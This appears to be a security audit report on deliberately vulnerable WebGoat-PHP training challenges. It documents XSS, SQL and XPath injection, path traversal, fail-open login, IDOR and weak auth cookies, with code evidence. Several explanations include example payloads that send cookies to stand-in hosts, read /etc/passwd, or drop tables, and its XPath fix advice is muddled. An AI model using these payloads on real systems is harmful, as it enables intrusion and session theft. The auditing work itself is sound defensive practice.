
## challenges/single/AccessControlMatrix/index.php

### [MEDIUM] Reflected XSS via unescaped POST parameters
- **File**: `challenges/single/AccessControlMatrix/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$string = "<h4>User $_POST[user] [".
    $userRoleTitle."] requested Resource $resource : ";
```
- **Explanation**: `$_POST['user']` and `$_POST['resource']` are written directly into the HTML response with no output encoding (`htmlspecialchars`). An attacker can submit a payload such as `user=<script>fetch('http://evil/?c='+document.cookie)</script>` (or `resource="><img src=x onerror=...>`) and the script is reflected into the page and executed in the victim's browser session. This allows session/cookie theft, CSRF-style actions performed as the victim, and page defacement. The same unescaped values are also used in the `Access Granted`/`Access Denied` branch (lines 78, 84) and appended to `$this->htmlContent` (line 87), so both parameters are exploitable.

## challenges/single/BusinessLayerAccessControl/index.php

### [HIGH] Missing server-side authorization on the "Delete" action allows any user (or no user) to delete arbitrary accounts
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:91`
- **CWE**: CWE-862
- **Evidence**:
```php
} elseif ($_POST['action'] == "Delete") {
    $loggedUser = $this->getSessionData(self::SESSION_NAME);

    if ($_POST['user'] == $loggedUser) {
        //User trying to delete himself. Error!!
        $this->addErrorMessage("Cannot delete itself");
    } else {

        $loggedInUserRole = $this->getRole($loggedUser);
        if ($loggedInUserRole == "employee") {
            $this->setCompleted(true);
        }

        $this->deleteUser($_POST['user']);
    }
}
```
- **Explanation**: The only "authorization" here is a UI hint (`showScreen2()` renders the Delete button only for `admin`), plus a check that the target is not the requester. The server never verifies that the session user has the `admin` role before executing `deleteUser()`. An attacker simply logs in as the lowest-privilege `employee` account (password `larry`/`curly`/`eric`/`tom`, seeded in plaintext at lines 308-315) and sends `POST action=Delete&user=7` to delete the admin account, or any other user. Worse, the branch is reachable with **no valid session at all**: with `$_POST['action']=Delete` and no session, `$loggedUser` is `null`, `getRole(null)` returns `null` (no rows matched, `$result[0]['role']` is undefined), the role comparison fails, and `deleteUser($_POST['user'])` still runs — giving an unauthenticated attacker arbitrary row deletion in the users table (denial of service / destruction of all accounts).

### [HIGH] Insecure direct object reference: any logged-in user can view every user's PII and credit card data
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:205`
- **CWE**: CWE-639
- **Evidence**:
```php
private function showScreen3()
{

    $userDetails = $this->getUsers($_POST['user']);

    $this->htmlContent .= "<div class='row'>
            <div class='col-md-6 col-md-offset-1'>
                <table class='table table-striped'>
                    ...
                    <tr>
                        <th>Credit Card</th>
                        <td>$userDetails[cc_no]</td>
                    </tr>
                    <tr>
                        <th>Card Limit</th>
                        <td>$userDetails[cc_limit]</td>
                    </tr>
```
- **Explanation**: The `View` action (line 87-90) passes straight to `showScreen3()`, which looks up the record purely by the attacker-supplied `$_POST['user']` identifier. There is no comparison against the session user and no role check, so an `employee` (who is only offered their own record in the `<select>`) can submit `POST action=View&user=7` and retrieve the admin's street address, phone, salary, credit-card number and card limit. The same tampering lets an employee read any other employee's record. This is a full horizontal/vertical privilege escalation exposing sensitive financial data.

### [MEDIUM] User passwords stored and compared in plaintext
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:265`
- **CWE**: CWE-256
- **Evidence**:
```php
private function validateLogin($user, $pass)
{
    $userResult = \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE id = ? and password = ?", $user, $pass);
    return (count($userResult) > 0 ? 1: 0);
}
```
```php
"CREATE TABLE ".self::TABLE_NAME."(id int not null auto_increment primary key,
role varchar(30) not null, first_name varchar(50), last_name varchar(50), password varchar(50),
```
- **Explanation**: Passwords are persisted in cleartext (`larry`, `curly`, `eric`, `tom`, `moe`, `david`, `john` — lines 308-321) and the login check performs a direct plaintext equality comparison. Any database read (SQL injection elsewhere, backup leak, DB file exposure, or the unauthenticated `SELECT *` reachable through the tampering above) yields every user's password immediately, and there is no hashing/salt so identical passwords are recognizable. Passwords should be stored with a slow salted hash (e.g. bcrypt/Argon2) and verified with `password_verify()`.

### [MEDIUM] No CSRF protection on state-changing POST requests (delete user / logout)
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:74`
- **CWE**: CWE-352
- **Explanation**: All state-changing operations (login, `action=Delete`, `action=Logout`) are plain `POST` forms with no anti-CSRF token and no `SameSite`/origin validation. A malicious page can auto-submit a hidden form to `challenges/single/BusinessLayerAccessControl/index.php` with `action=Delete&user=7` while an admin is logged in, silently deleting accounts. The lesson's forms (`showScreen1()`/`showScreen2()`) contain no token field, so no CSRF defense exists anywhere in the request path.

### [LOW] Database-sourced user fields rendered into HTML without output encoding
- **File**: `challenges/single/BusinessLayerAccessControl/index.php:161`
- **CWE**: CWE-79
- **Evidence**:
```php
<h4 style="display:inline">Welcome '.$currentUserDetails["first_name"].'</h4>
```
```php
$this->htmlContent .= "<option value='$user[id]'>$user[first_name] $user[last_name] ($user[role])</option>";
```
- **Explanation**: Values read from the users table are concatenated directly into the generated HTML/attribute context with no `htmlspecialchars()` escaping. Any path that lets an attacker influence a stored name (e.g. a future insert/registration path, an import routine, or direct DB manipulation enabled by the flaws above) results in stored XSS executing in the browser of any user who views the list or the profile page, enabling session/cookie theft. All dynamic output should be passed through `htmlspecialchars($value, ENT_QUOTES, 'UTF-8')`.

## challenges/single/FailOpenAuthentication/index.php

### [HIGH] Fail-open authentication bypass via malformed login request
- **File**: `challenges/single/FailOpenAuthentication/index.php:76-91`
- **CWE**: CWE-636 (Not Failing Securely / Fail-Open Authentication)
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);

try {
    if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
        // Login successful using valid valid credentials
        // Do nothing
    } else {
        // Login not successful. Delete the session, show the message
        $this->deleteSessionData(self::SESSION_NAME);
        $this->addErrorMessage("Invalid username or password");
    }
} catch (\Exception $e) {
    // Because of the exception session
    // is not deleted and Login in successful
    $this->setCompleted(true);
}
```
- **Explanation**: The session is populated with the attacker-supplied username *before* any credential validation, and the validation block is wrapped in a `try/catch` whose exception handler treats any error as a successful login. An unauthenticated attacker submits `username=webgoat` and omits the `password` parameter entirely (or sends it as an array, e.g. `password[]=`). The undefined-index/TypeError raised while evaluating `$_POST['password']` is caught by the `catch (\Exception $e)` branch, which calls `setCompleted(true)` and leaves the session data intact. The subsequent `getSessionData(self::SESSION_NAME)` check then renders the "Welcome" page, i.e. the attacker is logged in as `webgoat` without knowing the password. Any unexpected runtime error during authentication (DB outage, malformed input) likewise results in an authenticated session instead of a denial.

### [MEDIUM] Reflected XSS through unescaped username in welcome message
- **File**: `challenges/single/FailOpenAuthentication/index.php:76, 99-101, 118-123`
- **CWE**: CWE-79 (Improper Neutralization of Input During Web Page Generation)
- **Evidence**:
```php
$this->saveSessionData(self::SESSION_NAME, $_POST['username']);
...
if ($user = $this->getSessionData(self::SESSION_NAME)) {
    // If user is logged in show welcome message
    $this->showWelcomeMessage($user);
}
...
private function showWelcomeMessage($username)
{
    $this->removeHTMLForm();
    $this->htmlContent .= "<h4>Welcome $username.</h4><br>
    <form method='POST'><input type='submit' name='logout' value='Logout' class='btn btn-default'></form>";
}
```
- **Explanation**: The raw `username` POST value is stored in the session and later interpolated directly into the HTML output with no `htmlspecialchars()`/encoding. An attacker posts `username=<script>document.location='//evil.tld/?c='+document.cookie</script>` (or any payload that reaches the session, including via the fail-open path above). The value is echoed into the page body, executing attacker JavaScript in the victim's browser. This enables session/cookie theft, CSRF token exfiltration, and UI defacement.

### [MEDIUM] Hardcoded authentication credentials in source code
- **File**: `challenges/single/FailOpenAuthentication/index.php:31-32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
const USERNAME = "webgoat";
const PASSWORD = "webgoat";
```
- **Explanation**: The account used to authenticate the application is defined as compile-time constants in a publicly distributed source file. Anyone with read access to the repository, deployment artifact, or a directory-listing/backup leak of the file learns the valid credential pair and can log in directly, bypassing the need to exploit the fail-open condition. Credentials should be stored in a secret manager/environment configuration and compared with a slow hash.

## challenges/single/ForcedBrowsing/index.php

### [MEDIUM] Missing Authorization Check on Administrative Configuration Page (Forced Browsing)
- **File**: `challenges/single/ForcedBrowsing/index.php:64`
- **CWE**: CWE-425 (Forced Browsing) / CWE-284 (Improper Access Control)
- **Evidence**:
```php
if (preg_match("#/conf$#", $_REQUEST['__r'])) {
    $this->setCompleted(true);
    $this->showConfig();
}
```
- **Explanation**: The administrative configuration endpoint is reachable purely by guessing/knowing the URL path (`/conf`). The only gate is a regex match against the user-supplied `__r` request parameter — there is no authentication check, no role/permission check, and no server-side verification that the requester is an administrator. Any user (or anonymous/unprivileged session) who appends the guessable route (e.g. `?__r=/conf`) is granted access to the privileged configuration page, which in this lesson allows resetting the admin password. The lesson content itself confirms the flaw ("The config page is guessable and hackable"), but as shipped the code implements the vulnerable behavior: privileged functionality is exposed via a directly navigable URL with no access control, so an attacker can bypass the intended UI flow and invoke administrative actions directly. Remediation would be to enforce an authorization check (session role / admin flag) before rendering or acting on the configuration page, and to avoid relying on obscurity of the URL path as the only protection.

## challenges/single/ForgotPassword/index.php

### [MEDIUM] Hardcoded administrator password embedded in source code
- **File**: `challenges/single/ForgotPassword/index.php:34`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
const USERNAME = "admin";
const FAV_COLOR = "green";
const PASSWORD = "!sj@LHU88&2G";
```
- **Explanation**: The plaintext password for the `admin` account is stored as a class constant in a file that is part of the application source (and is typically also readable via the web server if the directory is served or if a source-disclosure/LFI flaw exists elsewhere in the app). Any user who can obtain the source — via a directory-listing misconfiguration, a backup/archive file, a VCS leak, or an LFI/path-traversal bug — recovers the admin credential immediately, with no need to interact with the reset flow. Storing production secrets in code also means they can never be rotated without a code change and are replicated to every deployment/clone of the repository.

### [MEDIUM] Knowledge-based password reset relying on guessable, enumerable "secret" with no rate limiting
- **File**: `challenges/single/ForgotPassword/index.php:71-87`
- **CWE**: CWE-521 (Weak Password Requirements) / CWE-307 (Improper Restriction of Excessive Authentication Attempts)
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    if ($_POST['username'] == self::USERNAME && $_POST['color'] == self::FAV_COLOR) {
        // If the submission is correct
        $this->setCompleted(true);
        ...
        $message = "<br><h4>Dear $_POST[username], your password is ".self::PASSWORD." </h4>";
        $this->htmlContent .= $message;
    } else {
        //Invalid combination
        $this->addErrorMessage("Invalid Request.");
    }
}
```
- **Explanation**: The "forgot password" recovery mechanism authorizes the reset purely from two attacker-supplied, low-entropy values: the well-known username `admin` and a favorite color drawn from a tiny, finite dictionary (a handful of common colors). There is no ownership verification (no email/SMS token, no security question with a non-public answer), no CAPTCHA, and no lockout, throttling, or attempt counter — the code's own hints state "There is no lock out policy in place, brute force your way!". An attacker can therefore enumerate the color space with a few dozen requests and be granted the plaintext password of the administrative account, which is then rendered back into the page. This is a full account-takeover path for the privileged user, and the same weakness applies to the `reset()`/`start()` flow since the same constants are used for authentication decisions.

## challenges/single/HTTPOnly/index.php

### [MEDIUM] Session cookie set without the HttpOnly flag (exposed to JavaScript/XSS)
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-1004
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The 7th argument of `setcookie()` is the `httponly` flag; it is explicitly set to `false`. The resulting `Set-Cookie: unique2u=SESSION-123456678` header therefore lacks the `HttpOnly` attribute, so the cookie is readable from JavaScript via `document.cookie`. Any XSS flaw elsewhere in the application (or a compromised third-party script on the same origin) can exfiltrate this session identifier with `new Image().src='http://attacker/?c='+document.cookie`, leading to session hijacking. The same call is repeated at line 76 with `httponly = true`, proving the flag is the only protection and that the default path leaves the cookie script-accessible.

### [LOW] Session cookie transmitted over unencrypted connections (missing Secure flag)
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-614
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The 6th argument (`secure`) is `null`/`false`, so the cookie is sent with plain HTTP requests as well as HTTPS. On a mixed-content or HTTP-only deployment the session value is transmitted in cleartext and can be captured by a network attacker (MitM, shared Wi-Fi) and replayed to impersonate the victim. The cookie should be issued with `secure = true` (and ideally `SameSite=Lax|Strict` and a scoped `path`/`domain`).

### [LOW] Hardcoded session-like credential embedded in the cookie value
- **File**: `challenges/single/HTTPOnly/index.php:60`
- **CWE**: CWE-798
- **Evidence**:
```php
setcookie("unique2u", "SESSION-123456678", null, null, null, null, false);
```
- **Explanation**: The cookie carries a static, source-code-embedded value that is formatted and used as a session identifier (`SESSION-123456678`). Because the value is identical for every user and every request, it provides no entropy and cannot be used to bind the cookie to a specific authenticated session; it is effectively a fixed, publicly known token that any party who has read the source can present. Session identifiers must be generated with a cryptographically secure random function (`random_bytes()`) server-side and bound to the authenticated user.

## challenges/single/HiddenFields/index.php

### [MEDIUM] Client-side enforcement of price via hidden form field (parameter tampering / business logic flaw)
- **File**: `challenges/single/HiddenFields/index.php:63-71`
- **CWE**: CWE-602 (Use of Client-Side Enforcement of Server-Side Security) / CWE-472 (External Control of Assumed-Immutable Web Parameter)
- **Evidence**:
```php
if (isset($_POST['submit'])) {

    $amountCharged = $_POST['quantity'] * $_POST['price'];
    $this->htmlContent .= "<h4>The total amount charged from your Credit Card: $amountCharged</h4>";

    if ($_POST['price'] < 3000) {
        $this->setCompleted(true);
    }
}
```
- **Explanation**: The authoritative price is never taken from a server-side data source (product table/session); it is accepted verbatim from the POST body, where it travels as a hidden `<input name="price">` that the browser (and the attacker) fully controls. An attacker simply intercepts the request and rewrites `price` (e.g. `price=1`), so the amount "charged from the Credit Card" is computed from an attacker-chosen value and the completion condition `price < 3000` is satisfied without any legitimate purchase. Any real deployment of this pattern lets a user buy an item for an arbitrary price, causing direct financial loss.

  Additionally the validation is a loose PHP comparison against a raw string: a non-numeric value such as `price=0x10` is compared as a *string* (`"0x10" < "3000"` → true), so the check passes while the multiplication yields `0`, showing the guard is not a robust server-side price validation. A correct fix is to look the price up server-side by product ID and compare against that stored value (and cast/validate with `is_numeric()`/`filter_var()`), never trusting a client-supplied amount.

  Note: the reflected `$amountCharged` is not exploitable for XSS because the multiplication operator forces the operands to numeric values, so no separate output-encoding finding is warranted here.

## challenges/single/LogSpoofing/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unescaped username parameter
- **File**: `challenges/single/LogSpoofing/index.php:73`
- **CWE**: CWE-79
- **Evidence**:
```php
$userName = urldecode($_POST['username']);

if (strpos($userName, "\n") !== false) {   // If the submission is correct
    $this->setCompleted(true);
    $userName = str_replace("\n", "<br>", $userName);   //To display a new line in HTML
}
$this->htmlContent .= " $userName";
```
- **Explanation**: The attacker-controlled `username` POST value is decoded and then concatenated directly into the HTML response (`$this->htmlContent`) with no output encoding (`htmlspecialchars`/`htmlentities`). The only transformation applied is `str_replace("\n", "<br>", ...)` and it only runs when the payload contains a newline character — a payload such as `<script>alert(document.cookie)</script>` (no newline) is echoed verbatim into the page body. The `urldecode()` call additionally allows the payload to be smuggled through a double-encoded request body, bypassing naive input filters upstream. An attacker can craft a link/form that posts a malicious `username` value, causing arbitrary JavaScript execution in the victim's browser in the context of the application origin — enabling session/cookie theft, CSRF-style actions, or page defacement. The lesson content is rendered inside the same document as the rest of the application, so the injected script runs with full origin privileges.

## challenges/single/NumericSQLInjection/index.php

### [HIGH] SQL Injection via string concatenation of user input
- **File**: `challenges/single/NumericSQLInjection/index.php:147`
- **CWE**: CWE-89
- **Evidence**:
```php
return \jf::SQL("SELECT * FROM ".self::TABLE_NAME. " WHERE station = ".$id); //Notice the concatenation
```
- **Explanation**: `$id` is taken directly from `$_POST['station']` (line 106) and concatenated into the SQL statement with no type check, escaping, or parameterization. An attacker can submit `station=1 OR 1=1` to return every row of the table, or use `UNION SELECT` to pull arbitrary data from other tables/columns (e.g. credentials from other lesson tables), and on MySQL with stacked queries (`; DROP TABLE ...`) can modify or destroy data. The `int` type hint in the docblock is not enforced in PHP, so any string is accepted.

### [MEDIUM] Reflected XSS through unescaped POST parameter echoed into HTML
- **File**: `challenges/single/NumericSQLInjection/index.php:89`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "<div class='alert alert-warning'>
    SELECT * FROM weather_info WHERE station = $_POST[station]</div></div></div>";
```
- **Explanation**: The raw `$_POST['station']` value is interpolated into the response HTML with no `htmlspecialchars()`/output encoding. An attacker can craft a link/form that posts `station=<script>document.location='http://evil/?c='+document.cookie</script>` and have it rendered back in the victim's browser, enabling session/cookie theft or arbitrary script execution in the application's origin. The same pattern repeats for the result rows (lines 111–115) and the option list (line 69), where database values are also emitted without escaping (stored XSS if attacker-controlled rows are inserted via the injection above).

## challenges/single/PathBasedAccessControl/index.php

### [HIGH] Path Traversal in file download parameter allows arbitrary file read
- **File**: `challenges/single/PathBasedAccessControl/index.php:86-92`
- **CWE**: CWE-22
- **Evidence**:
```php
$fileName = $_POST['file'];
$filePath = $allowedDir.$fileName;

if (file_exists($filePath)) {
    // Add pre tags so that file is displayed in actual format
    $this->htmlContent .= "$fileName<pre>";
    $this->htmlContent .= file_get_contents($filePath);
```
- **Explanation**: The user-supplied `file` parameter is concatenated directly onto the base directory with no validation, canonicalization, or restriction to the `files/` subdirectory. An attacker submits `file=../../../../../../etc/passwd` (or `....//` sequences, or an absolute path such as `/etc/passwd` after the prefix, or a PHP stream wrapper like `php://filter/convert.base64-encode/resource=index.php`) and the server reads and returns the contents of any file readable by the web server process, including source code, configuration files and credentials. The only check performed (`strpos($fileName, "/")`) merely decides whether the lesson is marked completed — it does not block the read, so the traversal is fully exploitable. Note the check also only fires when the file exists, so error-based probing of the filesystem is possible as well.

### [MEDIUM] Reflected XSS via unsanitized file name and file contents
- **File**: `challenges/single/PathBasedAccessControl/index.php:91-92`
- **CWE**: CWE-79
- **Evidence**:
```php
$this->htmlContent .= "$fileName<pre>";
$this->htmlContent .= file_get_contents($filePath);
$this->htmlContent .= "</pre>";
```
- **Explanation**: Both the attacker-controlled `$fileName` and the raw contents of the read file are concatenated into the HTML response without any output encoding (no `htmlspecialchars()`/`htmlentities()`). A request such as `file=<script>document.location='http://evil/?c='+document.cookie</script>` — which also satisfies the `file_exists()` check if a matching file is created or a traversal payload is used — is echoed verbatim into the page, executing JavaScript in the victim's browser. Combined with the path traversal above, an attacker can also read and inject HTML/JS from any writable file on the server, enabling cookie/session theft and CSRF-style actions against the authenticated WebGoat user.

## challenges/single/SessionFixation/index.php

### [HIGH] Stored/Reflected XSS via unescaped user-supplied e-mail content
- **File**: `challenges/single/SessionFixation/index.php:148`
- **CWE**: CWE-79
- **Evidence**:
```
    79	                $this->saveSessionData(self::SESSION_STAGE1, $_POST['content']); //Save the email contents
   ...
   145	    private function showStage2($emailContent)
   146	    {
   147	        $this->htmlContent .= file_get_contents(__DIR__."/stage2.html");
   148	        $this->htmlContent .= $emailContent;
   149	    }
```
- **Explanation**: The attacker-controlled `$_POST['content']` value is stored in the session and later concatenated verbatim into the HTML page that is rendered to the browser, with no `htmlspecialchars()`/escaping of any kind. A payload such as `<script>fetch('//attacker/?c='+document.cookie)</script>` submitted in the `content` field is echoed back on the stage-2 page and executed in the victim's browser. This allows session/cookie theft, CSRF-token exfiltration and arbitrary actions performed in the authenticated user's context (the page is rendered inside the WebGoat authenticated application frame).

### [MEDIUM] XSS via Host header / Request URI injection into HTML attribute
- **File**: `challenges/single/SessionFixation/index.php:126`
- **CWE**: CWE-79
- **Evidence**:
```
   125	        $anchor = "<a href='?'";
   126	        $anchorWithURL = "<a href='//$_SERVER[HTTP_HOST]$_SERVER[REQUEST_URI]'";
   127	
   128	        $this->htmlContent = str_replace($anchor, $anchorWithURL, $this->htmlContent);
```
- **Explanation**: `$_SERVER['HTTP_HOST']` is fully controlled by the client through the `Host` header, and `$_SERVER['REQUEST_URI']` is attacker-controlled request-line data. Both are interpolated into a single-quoted HTML attribute without encoding. A request such as `GET /webgoat/challenges/single/SessionFixation/?x='><script>alert(document.cookie)</script> HTTP/1.1` with `Host: evil.com` breaks out of the `href` attribute and injects script into the stage-1 page. This yields reflected XSS that can be delivered via a crafted link or a malicious `Host` header in a shared/proxied environment.

### [MEDIUM] Session fixation: attacker-supplied session identifier accepted and never regenerated on login
- **File**: `challenges/single/SessionFixation/index.php:83-101`
- **CWE**: CWE-384
- **Evidence**:
```
    83	        } elseif ($this->getSessionData(self::SESSION_LEVEL) == 2 && isset($_GET['SID'])) {
    84	            // Correct submission of Stage 2
    85	            $this->saveSessionData(self::SESSION_LEVEL, 3);
    86	            $this->saveSessionData(self::SESSION_STAGE2, $_GET['SID']);
   ...
    87	        } elseif ($this->getSessionData(self::SESSION_LEVEL) == 3 && isset($_POST['stage3'])) {
    88	            // Submission of Stage 3
    89	            if ($_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD) {
    90	                // Valid Login
    91	                $this->saveSessionData(self::SESSION_LEVEL, 4);
```
- **Explanation**: The session identifier is taken directly from the request (`$_GET['SID']`) and is bound to the authenticated session state. After successful authentication (stage 3 → level 4) the session identifier is never regenerated (`session_regenerate_id(true)` is never called), and the pre-authentication value supplied by the attacker continues to identify the now-authenticated session (level 5 compares `$_GET['SID']` against the stored attacker-chosen value and completes the lesson). An attacker who can plant a known SID in a victim's browser (e.g. via the injected link/cookie) hijacks the authenticated session, since the ID survives the privilege transition.

### [LOW] Hardcoded authentication credentials in source code
- **File**: `challenges/single/SessionFixation/index.php:34-35`
- **CWE**: CWE-798
- **Evidence**:
```
    34	    const USERNAME = "Jane";
    35	    const PASSWORD = "tarzan";
```
- **Explanation**: Credentials are embedded as plaintext constants in the source tree and are compared directly against user input (`$_POST['username'] == self::USERNAME && $_POST['password'] == self::PASSWORD`), with no hashing, salting, or rate limiting. Anyone with read access to the repository (or a deployed instance where the file is served/accessible) obtains valid credentials, and the plaintext comparison also makes the account vulnerable to trivial credential reuse.

## challenges/single/WeakAuthenticationCookie/index.php

### [HIGH] Authentication cookie uses reversible, unsalted-by-design obfuscation instead of a keyed MAC (cookie forgery / authentication bypass)
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:131`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```php
    private function encode($string)
    {
        for ($i = 0; $i < strlen($string); $i++) {
            $string[$i] = chr(ord($string[$i]) + 1);
        }

        return strrev($string);
    }
```
and the verification logic:
```php
            if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME1);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME2.self::SALT)) {
                $this->showWelcomeMessage(self::USERNAME2);
            } elseif ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME3.self::SALT)) {
                // If the cookie is correctly guessed
                $this->showWelcomeMessage(self::USERNAME3);
                $this->setCompleted(true);
            }
```
- **Explanation**: The "authentication token" is only a Caesar-shift (`chr(ord+1)`) plus `strrev()` of `username . SALT`, with the salt hardcoded in the source (`const SALT = "12345";`). There is no secret key, no HMAC, no server-side session state, and no expiry. The encoding is fully reversible and the key material is public, so anyone can compute the valid cookie for any account: e.g. `alice12345` → shift each byte +1 → `bmjdf23456` → reversed → `65432fdjnb`. Setting `AuthCookie=65432fdjnb` authenticates as `alice` without ever supplying credentials, and the lesson is marked completed. This is a complete authentication bypass / session-forgery flaw (CWE-330 weak crypto, CWE-347 missing integrity check).

### [MEDIUM] Hardcoded credentials and hardcoded cryptographic salt in source
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:32`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```php
    const USERNAME1 = "webgoat";
    const USERNAME2 = "owasp";
    const USERNAME3 = "alice";
    const SALT = "12345";
```
```php
              if ($_POST['username'] == self::USERNAME1 && $_POST['password'] == self::USERNAME1) {
```
- **Explanation**: Valid username/password pairs (`webgoat/webgoat`, `owasp/owasp`) and the token salt are embedded in the source code, which is normally readable by the web server user or exposed through source-disclosure bugs. The salt is a 5-digit constant, so even if the encoding were stronger, the token space would be trivially brute-forceable. Any user who can read the code (or guess the trivial password pairs) authenticates directly, and the shared static salt means tokens are identical across all deployments/environments.

### [MEDIUM] Authentication cookie set without Secure and HttpOnly flags
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:72`
- **CWE**: CWE-1004 (Sensitive Cookie Without 'HttpOnly' Flag) / CWE-614 (Sensitive Cookie Without 'Secure' Attribute)
- **Evidence**:
```php
                  setcookie(self::AUTH_COOKIE, $this->encode(self::USERNAME1.self::SALT));
```
- **Explanation**: `setcookie()` is called with only name and value, so the `Secure`, `HttpOnly` and `SameSite` attributes are all absent. The session/authentication cookie is therefore transmitted over plaintext HTTP (sniffable on the wire, e.g. on shared networks) and is readable by client-side JavaScript, so any XSS elsewhere in the application can exfiltrate it and replay it to impersonate the user. The logout path (`setcookie(self::AUTH_COOKIE, "", time() - 3600)`) has the same deficiency and additionally leaves the cookie path/domain unset, so it may not fully clear the original cookie.

### [LOW] Authentication decisions rely on loose (`==`) comparison of attacker-controlled cookie value
- **File**: `challenges/single/WeakAuthenticationCookie/index.php:91`
- **CWE**: CWE-697 (Incorrect Comparison)
- **Evidence**:
```php
            if ($_COOKIE[self::AUTH_COOKIE] == $this->encode(self::USERNAME1.self::SALT)) {
```
- **Explanation**: The cookie value is fully attacker-controlled and is compared with the loose `==` operator instead of `===`/`hash_equals()`. Loose comparison performs type juggling, so numeric-looking cookie strings can be coerced to integers and compared numerically (e.g. `"0" == "0e12345"` is true), which can cause unintended matches and also makes the check non-constant-time. Using `hash_equals()` on `$_COOKIE[...]` versus the expected token would remove both the juggling risk and the timing side channel.

## challenges/single/XPATHInjection/index.php

### [HIGH] XPath Injection in login authentication query
- **File**: `challenges/single/XPATHInjection/index.php:70`
- **CWE**: CWE-643 (Improper Neutralization of Data within XPath Expressions ('XPath Injection'))
- **Evidence**:
```php
$employees = $xml->xpath("/employees/employee[loginID='$_POST[username]' and passwd='$_POST[pass]']");
```
- **Explanation**: The `username` and `pass` POST parameters are concatenated directly into the XPath expression with no escaping, quoting, or parameterization. An attacker can break out of the string literal and inject arbitrary XPath predicates, e.g. `username=' or '1'='1` / `pass=' or '1'='1`, or `username=admin' or 1=1 or 'a'='a`. This makes the predicate always true, causing the query to return every `<employee>` node in `employees.xml`; the code then treats `count($employees) > 1` as a successful login and calls `setCompleted(true)`, resulting in complete authentication bypass. More powerful payloads can also be used to extract arbitrary data from the XML document (e.g. `pass'] | //user/password/text()`), and malformed expressions can trigger errors/DoS on the XML parser. The fix is to use `SimpleXMLElement::xpath()` with a variable-bound expression (e.g. `sprintf("/employees/employee[loginID='%s' and passwd='%s']", ...)` is still unsafe — instead bind values via `xpath($expr, $node, $xpathContext)` or escape quotes with `quoteXPath`-style helpers / `htmlspecialchars`+quote doubling) so that user input can never alter the query structure.

## challenges/single/XSS1/index.php

### [HIGH] Reflected Cross-Site Scripting (XSS) via unescaped `pin` parameter
- **File**: `challenges/single/XSS1/index.php:68-72`
- **CWE**: CWE-79
- **Evidence**:
```php
$pin = $_POST['pin'];

if (!is_numeric($pin) || (strlen($pin) != 3)) {
    $message = "Sorry, the pin '$pin' is Invalid";
    $this->htmlContent .= "<div class='text-center alert alert-danger'>$message</div>";
}
```
- **Explanation**: The `pin` POST parameter is concatenated directly into the HTML response with no output encoding (no `htmlspecialchars()`), so any attacker-controlled markup in `pin` is reflected verbatim into the page. A request such as `POST /.../XSS1` with `pin=<script>alert(document.cookie)</script>` (which fails the `is_numeric`/length check and therefore reaches the vulnerable branch) causes the browser of the victim to execute the injected script in the context of the application's origin. This allows session/JSESSIONID theft, CSRF-token exfiltration, and arbitrary actions performed as the authenticated user (e.g., reading the credit-card form fields referenced in the lesson hints). The same injection point also permits attribute/tag-based payloads to break out of the surrounding `<div>` markup.

## challenges/single/XSS2/index.php

### [HIGH] Stored Cross-Site Scripting (XSS) via unescaped message output
- **File**: `challenges/single/XSS2/index.php:78`
- **CWE**: CWE-79
- **Evidence**:
```php
$allMessages = $this->getMessages();
if ($allMessages) {     //If there are some messages
    foreach ($allMessages as $message) {
        $this->htmlContent .= "<li>$message[message]</li>";
    }
}
```
- **Explanation**: The user-supplied `$_POST['message']` is persisted verbatim by `addMessage()` (line 111, parameterized so no SQL injection) and later written into the HTML response at line 78 with no output encoding (`htmlspecialchars`/`htmlentities`) or sanitization. An attacker submits a message such as `<script>document.location='http://evil.tld/?c='+document.cookie</script>`; the payload is stored in `lesson_XSS2_messages` and rendered for every user who loads the lesson, executing in their browser session. This allows session/cookie theft, CSRF-token exfiltration, and actions performed as the victim (e.g. admin account takeover). Because the value is stored and replayed to other users, it is a persistent/stored XSS rather than reflected.

## challenges/single/XSS3/index.php

### [MEDIUM] Reflected XSS via unescaped `$_POST['message']`
- **File**: `challenges/single/XSS3/index.php:62`
- **CWE**: CWE-79
- **Evidence**:
```php
        if (isset($_POST['submit'])) {
            $this->addMessage($_POST['message']);
        }
```
- **Explanation**: The raw request parameter `message` is taken from the POST body and handed to `addMessage()` with no `htmlspecialchars()`/`strip_tags()`/validation. The message is stored in the lesson's message list and later rendered back into the lesson page HTML (the feedback/message area), so an attacker can submit a payload such as `message=<script>alert(document.cookie)</script>` (or an `<img src=x onerror=...>` payload) and have it interpreted as markup/HTML in the victim's browser when the page is re-rendered. This yields reflected XSS in the context of the WebGoat origin, allowing cookie/session theft, CSRF-token exfiltration, or arbitrary actions performed as the victim. The fact that the intended challenge vector is DOM-based (URL fragment handled by `content.html`) does not protect this server-side sink — the POST value is echoed into the HTML response independently of the fragment.
